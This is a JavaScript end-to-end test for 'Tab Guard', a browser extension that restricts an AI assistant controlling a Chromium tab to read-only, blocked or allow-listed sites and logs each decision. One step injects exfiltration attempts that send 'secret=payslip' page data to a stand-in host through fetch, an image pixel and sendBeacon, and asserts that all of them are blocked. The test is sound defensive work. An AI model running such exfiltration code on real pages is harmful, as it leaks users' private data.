// node tests/browser/tab_guard/run.mjs
//
// Tab Guard end to end, in a real Chromium: the extension, botrbac's native messaging
// host, a role as the website would send it, a stand-in assistant that drives a tab
// through the debugger, and the audit rows that would go to Activity. Not part of
// scripts/check: it needs a browser (Playwright's Chromium, or CHROMIUM=/path/to/chrome).
import assert from "node:assert/strict";
import { botrbacHome, launch, sleep } from "./browser.mjs";
import { serve } from "./site.mjs";

const PORT = 8137;
const MAIL = `http://mail.test:${PORT}/`;
const OTHER = `http://other.test:${PORT}/`;
const SETTLE = 1200; // longer than the guard's poll

const { server, posts, hits } = await serve(PORT);
const botrbac = botrbacHome();
botrbac.role(["*"]);
const { guard, agent, close } = await launch({ link: botrbac.link });
const A = (name, ...args) => agent.call((n, a) => self.agent[n](...a), name, args);
// `guarded`, `rules`, `status` and `refresh` are the worker's own.
const taken = () => guard.call(() => [...guarded.keys()]);
const local = async () => (await guard.call(async () => (await chrome.storage.local.get("log")).log || [])).map((r) => r.kind);
const hasBar = (tab) =>
  agent.call(async (id) => (await chrome.scripting.executeScript({ target: { tabId: id }, func: () => Boolean(document.querySelector("[data-botrbac-bar]")) }))[0].result, tab);
// The role changes on the website; the extension hears of it at its next check.
async function role(patterns) {
  botrbac.role(patterns);
  await guard.call(() => refresh());
}
const post = (tab) => A("run", tab, "fetch('/send',{method:'POST'}).then(r=>r.text()).catch(()=>'blocked')");
let failed = 0;
async function step(name, fn) {
  try {
    await fn();
    console.log("ok   ", name);
  } catch (error) {
    failed++;
    console.log("FAIL ", name, "\n      ", String(error.message).split("\n").slice(0, 3).join(" "));
  }
}

try {
  const tab = await A("open", MAIL);
  await sleep(SETTLE);

  await step("the extension is linked to this computer's role", async () => {
    const status = await guard.call(() => status);
    assert.equal(status.linked, true, status.error);
    assert.equal(status.role, "Browser test");
  });

  // ---- a role with no website rules: everything is accepted ------------------------
  await A("attach", tab);
  await sleep(SETTLE);
  await step("no rules: the assistant's tab is noticed and nothing is limited", async () => {
    assert.deepEqual(await taken(), [tab]);
    assert.equal(await hasBar(tab), false);
    assert.equal(await post(tab), "delivered");
    await A("click", tab, "#send");
    await sleep(500);
    assert.match(await A("run", tab, "document.querySelector('#result').textContent"), /^Sent/);
    assert.equal(await A("goto", tab, OTHER), "ok");
    await sleep(600);
    assert.equal(await A("run", tab, "location.hostname"), "other.test");
    assert.equal(botrbac.rows().length, 0);
  });
  posts.length = 0;
  await A("goto", tab, MAIL);
  await sleep(SETTLE);

  // ---- the person adds a rule while the assistant is working -------------------------
  await role(["*", "site-read/mail.test"]);
  await sleep(600);
  await step("look only, added mid-session: holds without the assistant starting again", async () => {
    assert.equal(await hasBar(tab), true);
    assert.equal(await post(tab), "blocked");
  });
  await step("look only: a click on Send sends nothing", async () => {
    await A("click", tab, "#send");
    await sleep(600);
    assert.match(await A("run", tab, "document.querySelector('#result').textContent"), /^Not sent/);
  });
  await step("look only: a form that posts by leaving the page is stopped too", async () => {
    await A("run", tab, "document.querySelector('#plain').submit()");
    await sleep(700);
    assert.deepEqual(posts, []);
  });
  await step("look only is per site: another site still works", async () => {
    await A("goto", tab, MAIL);
    await sleep(SETTLE);
    assert.equal(await A("goto", tab, OTHER), "ok");
    await sleep(SETTLE);
    assert.equal(await hasBar(tab), false);
    assert.equal(await post(tab), "delivered");
    assert.deepEqual(posts, [`other.test:${PORT}/send`]);
    // ...but not as a way to write to the look-only site from there.
    const cross = await A("run", tab, `fetch('${MAIL}send',{method:'POST',mode:'no-cors'}).then(()=>'went').catch(()=>'blocked')`);
    assert.equal(cross, "blocked");
  });
  posts.length = 0;
  await A("goto", tab, MAIL);
  await sleep(SETTLE);
  await A("detach", tab);
  await sleep(SETTLE);
  await step("when the assistant leaves, the person can send again", async () => {
    assert.deepEqual(await taken(), []);
    assert.equal(await hasBar(tab), false);
    await agent.call((id) => chrome.scripting.executeScript({ target: { tabId: id }, world: "MAIN", func: () => sendReply() }), tab);
    await sleep(500);
    assert.deepEqual(posts, [`mail.test:${PORT}/send`]);
  });

  // ---- sites assistants are kept off ------------------------------------------------
  await role(["*", "site-off/other.test"]);
  await A("attach", tab);
  await sleep(SETTLE);
  await step("a site that is off: the assistant cannot open it", async () => {
    assert.equal(await A("goto", tab, OTHER), "net::ERR_BLOCKED_BY_CLIENT");
  });
  await A("goto", tab, MAIL);
  await sleep(SETTLE);
  await step("a site that is off: no request reaches it from the assistant's tab", async () => {
    const out = await A("run", tab, `fetch('${OTHER}?q=1',{mode:'no-cors'}).then(()=>'went').catch(()=>'blocked')`);
    assert.equal(out, "blocked");
    assert.equal(await post(tab), "delivered"); // the site it is on is not limited
  });
  const away = await A("open", OTHER);
  await sleep(SETTLE);
  await A("attach", away);
  await sleep(SETTLE);
  await step("a tab taken while on a site that is off is moved away", async () => {
    assert.match(await A("url", away), /^chrome-extension:\/\/.*blocked\.html/);
  });
  await step("...and the assistant has lost its hold on that tab", async () => {
    await assert.rejects(A("text", away));
  });
  await A("detach", tab);
  await sleep(SETTLE);

  // ---- only these sites ---------------------------------------------------------------
  await role(["*", "site/mail.test"]);
  await A("attach", tab);
  await sleep(SETTLE);
  await step("only these sites: a page on the list cannot send what it shows to another site", async () => {
    hits.length = 0;
    const other = JSON.stringify(OTHER);
    const tried = await A(
      "run",
      tab,
      `(async () => {
        const out = [];
        out.push(await fetch(${other} + "collect?secret=payslip", { mode: "no-cors" }).then(() => "sent", () => "blocked"));
        out.push(await fetch(${other} + "steal", { method: "POST", mode: "no-cors", body: "x" }).then(() => "sent", () => "blocked"));
        out.push(await new Promise((ok) => { const i = new Image(); i.onload = () => ok("sent"); i.onerror = () => ok("blocked"); i.src = ${other} + "pixel?secret=payslip"; }));
        navigator.sendBeacon(${other} + "beacon", "payslip");
        out.push(await fetch("/").then((r) => (r.ok ? "own site ok" : "own site failed"), () => "own site blocked"));
        return out.join(", ");
      })()`,
    );
    await sleep(500);
    assert.equal(tried, "blocked, blocked, blocked, own site ok");
    assert.deepEqual(hits.filter((h) => h.includes("other.test")), [], "something reached the other site");
  });
  await step("only these sites: the tab cannot be taken anywhere else", async () => {
    assert.equal(await A("goto", tab, OTHER), "net::ERR_BLOCKED_BY_CLIENT");
  });
  await A("detach", tab);
  await sleep(SETTLE);

  // ---- what reaches Activity ---------------------------------------------------------
  await step("the rows for Activity name the rule that fired and no address", async () => {
    const rows = botrbac.rows();
    const said = new Set(rows.map((r) => `${r.tool} ${r.decision} ${r.reason}`));
    for (const want of [
      "tab-guard/write deny site-read mail.test",
      "tab-guard/open deny site-off other.test",
      "tab-guard/open deny not on the role's site list",
    ]) {
      assert.ok(said.has(want), `no row: ${want}\n${[...said].join("\n")}`);
    }
    for (const row of rows) {
      assert.equal(row.role, "Browser test");
      assert.equal(row.via, "tab-guard");
      assert.doesNotMatch(JSON.stringify(row), /8137|http|send/);
    }
    assert.ok(rows.length <= 8, `${rows.length} rows: the same rule is reported once a minute`);
  });
  await step("the popup's own list has the rest, and stays in the browser", async () => {
    const seen = new Set(await local());
    for (const kind of ["taken", "released", "blocked-write", "blocked-site", "outside"]) {
      assert.ok(seen.has(kind), `no ${kind} line`);
    }
  });
} finally {
  close();
  server.close();
  botrbac.remove();
}
console.log(failed ? `\n${failed} failed` : "\nall passed");
process.exit(failed ? 1 : 0);
